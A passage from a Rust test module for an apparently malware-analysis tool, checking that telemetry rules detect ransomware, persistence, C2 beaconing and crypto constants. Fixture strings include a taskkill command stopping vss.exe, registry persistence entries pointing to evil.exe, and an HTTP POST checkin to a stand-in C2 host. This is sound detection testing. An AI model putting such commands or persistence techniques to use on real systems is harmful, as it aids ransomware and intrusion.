    }

    #[test]
    fn computes_score_breakdown_and_renders_in_html_and_markdown() {
        let events = vec![
            TelemetryEvent::new_now(
                EventKind::ProcessStart,
                r"C:\Windows\System32\taskkill.exe /f /im vss.exe",
                TelemetrySource::GuestAgent,
            ),
            TelemetryEvent::new_now(
                EventKind::RegistryWrite,
                r"HKCU\Software\Microsoft\Active Setup\Installed Components\{1111}\StubPath = evil.exe",
                TelemetrySource::GuestAgent,
            ),
            TelemetryEvent::new_now(
                EventKind::DnsQuery,
                "beaconing.evil.invalid",
                TelemetrySource::HostNetworkSink,
            ),
        ];
        let rep = analyze_telemetry("case-bd", &"4".repeat(64), b"plain", &events);
        assert!(rep.findings.iter().any(|f| f.rule_id == "KDX-DYN-030"));
        assert!(rep.findings.iter().any(|f| f.rule_id == "KDX-DYN-032"));
        assert!(rep.tags.contains(&"ransomware".to_string()));
        assert!(rep.tags.contains(&"persistence".to_string()));
        assert!(!rep.score_breakdown.is_empty());
        assert!(rep.score_breakdown.iter().all(|c| c.weight > 0));

        let html = render_html_report(&rep, &events);
        assert!(html.contains("Risk Skoru Dağılımı"));
        assert!(html.contains("KDX-DYN-030"));

        let md = export::render_markdown_summary(&rep);
        assert!(md.contains("Risk Skoru Dağılımı"));
        assert!(md.contains("KDX-DYN-030"));
    }

    #[test]
    fn detects_crypto_sbox_ja3_http_and_mutex_pipes_and_reevaluates_rules() {
        // 1. PDB must never trigger crypto or mutex extractors.
        let mut pdb = b"Microsoft C/C++ MSF 7.00\r\nDS\0".to_vec();
        pdb.extend_from_slice(&[
            0x63, 0x7c, 0x77, 0x7b, 0xf2, 0x6b, 0x6f, 0xc5, 0x30, 0x01, 0x67, 0x2b, 0xfe, 0xd7,
            0xab, 0x76,
        ]);
        pdb.extend_from_slice(b" \\\\.\\pipe\\pdb_ignored ");
        let pdb_rep = analyze_telemetry("case-pdb-v11", &"a".repeat(64), &pdb, &[]);
        assert_eq!(pdb_rep.risk_score, 0);
        assert!(pdb_rep.findings.is_empty());
        assert!(pdb_rep.iocs.mutexes_and_pipes.is_empty());

        // 2. PE with AES Forward S-Box + ChaCha20 constant + Named Pipe/Mutex triggers KDX-STAT-010.
        let mut pe = vec![0u8; 0x300];
        pe[0..2].copy_from_slice(b"MZ");
        pe[0x3c..0x40].copy_from_slice(&0x80u32.to_le_bytes());
        pe[0x80..0x84].copy_from_slice(b"PE\0\0");
        pe[0x84..0x86].copy_from_slice(&0x8664u16.to_le_bytes());
        pe[0x86..0x88].copy_from_slice(&1u16.to_le_bytes());
        pe[0x94..0x96].copy_from_slice(&0xf0u16.to_le_bytes());
        pe[0x98..0x9a].copy_from_slice(&0x020bu16.to_le_bytes());
        pe.extend_from_slice(&[
            0x63, 0x7c, 0x77, 0x7b, 0xf2, 0x6b, 0x6f, 0xc5, 0x30, 0x01, 0x67, 0x2b, 0xfe, 0xd7,
            0xab, 0x76,
        ]);
        pe.extend_from_slice(b" expand 32-byte k Global\\KineDexTestMutex \\\\.\\pipe\\kdxsync01 ");

        let events = vec![
            TelemetryEvent::new_now(
                EventKind::NetworkConnection,
                "tls-sni:c2.evil.invalid [ver=0x0303 ciphers=4 ja3_hash=0123456789abcdef0123456789abcdef ja3=771,4865] (127.0.0.1:443)",
                TelemetrySource::HostNetworkSink,
            ),
            TelemetryEvent::new_now(
                EventKind::NetworkConnection,
                "http POST c2.evil.invalid/checkin [ua=python-requests/2.31; body=id=1] (127.0.0.1:80)",
                TelemetrySource::HostNetworkSink,
            ),
            TelemetryEvent::new_now(
                EventKind::RegistryWrite,
                r"HKLM\SYSTEM\CurrentControlSet\Services\EvilSvc\ImagePath = C:\Temp\svc.exe",
                TelemetrySource::GuestAgent,
            ),
        ];

        let rep = analyze_telemetry("case-v11", &"b".repeat(64), &pe, &events);
        assert!(rep.findings.iter().any(|f| f.rule_id == "KDX-STAT-010"));
        assert!(rep.findings.iter().any(|f| f.rule_id == "KDX-DYN-036"));
        assert!(rep.findings.iter().any(|f| f.rule_id == "KDX-NET-005"));
        assert!(rep.tags.contains(&"crypto".to_string()));
        assert!(rep.tags.contains(&"ransomware".to_string()));
        assert!(
            rep.iocs
                .ja3_hashes
                .contains(&"0123456789abcdef0123456789abcdef".to_string())
        );
        assert_eq!(rep.iocs.http_requests.len(), 1);
        assert!(
            rep.iocs
                .mutexes_and_pipes
                .iter()
                .any(|m| m == "Global\\KineDexTestMutex")
        );
        assert!(
            rep.iocs
                .mutexes_and_pipes
                .iter()
                .any(|m| m == "\\\\.\\pipe\\kdxsync01")
        );

        let re = reevaluate_report(&rep, &events);
        assert!(re.findings.iter().any(|f| f.rule_id == "KDX-STAT-010"));
        assert!(re.findings.iter().any(|f| f.rule_id == "KDX-NET-005"));
        assert_eq!(re.iocs.ja3_hashes, rep.iocs.ja3_hashes);
    }
}
